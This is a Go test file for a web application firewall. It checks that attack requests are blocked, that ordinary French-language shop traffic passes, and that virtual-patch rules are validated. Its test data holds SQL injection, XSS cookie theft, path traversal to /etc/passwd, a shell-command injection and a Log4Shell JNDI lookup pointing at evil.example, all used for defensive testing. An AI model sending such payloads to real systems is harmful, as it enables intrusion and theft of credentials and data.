// Copyright (c) 2026 SamGhosted. All rights reserved.
// Part of SENTINEL / GHOST. Proprietary: no copy, modification or distribution
// without the author's written permission (see LICENSE at the repository root).

package apicu

import (
	"net/http/httptest"
	"net/netip"
	"net/url"
	"strings"
	"testing"
)

var testWAF *WAF

func waf(t *testing.T) *WAF {
	t.Helper()
	if testWAF == nil {
		w, err := NewWAF(WAFConfig{})
		if err != nil {
			t.Fatal(err)
		}
		testWAF = w
	}
	return testWAF
}

func xreq(method, target, body string) *Exchange {
	r := httptest.NewRequest(method, target, strings.NewReader(body))
	r.Header.Set("User-Agent", "Mozilla/5.0 (X11; Linux x86_64) Firefox/128.0")
	r.Header.Set("Accept", "text/html")
	if body != "" {
		r.Header.Set("Content-Type", "application/x-www-form-urlencoded")
	}
	return &Exchange{ID: "t", Req: r, Body: []byte(body), Client: netip.MustParseAddr("198.51.100.7")}
}

func TestWAFBlocksAttacks(t *testing.T) {
	w := waf(t)
	attacks := map[string]*Exchange{
		"sqli-query": xreq("GET", "/produits?id="+url.QueryEscape("1' OR '1'='1' -- "), ""),
		"sqli-union": xreq("GET", "/produits?id="+url.QueryEscape("1 UNION SELECT username,password FROM users"), ""),
		"xss-query":  xreq("GET", "/recherche?q="+url.QueryEscape("<script>alert(document.cookie)</script>"), ""),
		"xss-body":   xreq("POST", "/commentaire", "texte="+url.QueryEscape("<img src=x onerror=alert(1)>")),
		"lfi":        xreq("GET", "/telecharger?fichier="+url.QueryEscape("../../../../etc/passwd"), ""),
		"rce":        xreq("GET", "/ping?hote="+url.QueryEscape("8.8.8.8; cat /etc/passwd"), ""),
		"log4shell":  xreq("GET", "/?x="+url.QueryEscape("${jndi:ldap://evil.example/a}"), ""),
		"scanner-ua": func() *Exchange { x := xreq("GET", "/", ""); x.Req.Header.Set("User-Agent", "sqlmap/1.7"); return x }(),
	}
	for name, x := range attacks {
		if d := w.Inspect(x); d.Verdict != Block {
			t.Errorf("%s not blocked", name)
		}
	}
}

func TestWAFLetsNormalTrafficThrough(t *testing.T) {
	w := waf(t)
	normal := []*Exchange{
		xreq("GET", "/", ""),
		xreq("GET", "/produits?categorie=chaussures&page=2&tri=prix", ""),
		xreq("GET", "/recherche?q="+url.QueryEscape("pull en laine d'été"), ""),
		xreq("POST", "/contact", "nom=Martin&email=a.martin%40exemple.fr&message="+url.QueryEscape("Bonjour, je voudrais savoir si la commande 1234 est partie. Merci !")),
		xreq("GET", "/static/app.js?v=3", ""),
	}
	for _, x := range normal {
		if d := w.Inspect(x); d.Verdict != Pass {
			t.Errorf("%s %s blocked: %s", x.Req.Method, x.Req.URL, d.Reason)
		}
	}
}

func TestVirtualPatchGuarded(t *testing.T) {
	if _, err := NewWAF(WAFConfig{VirtualPatches: []string{`SecRule REQUEST_URI "@beginsWith /old-admin" "id:942100,phase:1,deny,status:403"`}}); err == nil {
		t.Error("a patch reusing a CRS id was accepted")
	}
	if _, err := NewWAF(WAFConfig{VirtualPatches: []string{`SecRuleRemoveById 942100`}}); err == nil {
		t.Error("a patch removing a CRS rule was accepted")
	}
	w, err := NewWAF(WAFConfig{VirtualPatches: []string{`SecRule REQUEST_FILENAME "@beginsWith /wp-content/plugins/vieille-extension/" "id:9000001,phase:1,deny,status:403,msg:'patch virtuel'"`}})
	if err != nil {
		t.Fatal(err)
	}
	if d := w.Inspect(xreq("GET", "/wp-content/plugins/vieille-extension/upload.php", "")); d.Verdict != Block || d.Rule != "CRS-9000001" {
		t.Errorf("virtual patch not applied: %+v", d)
	}
}
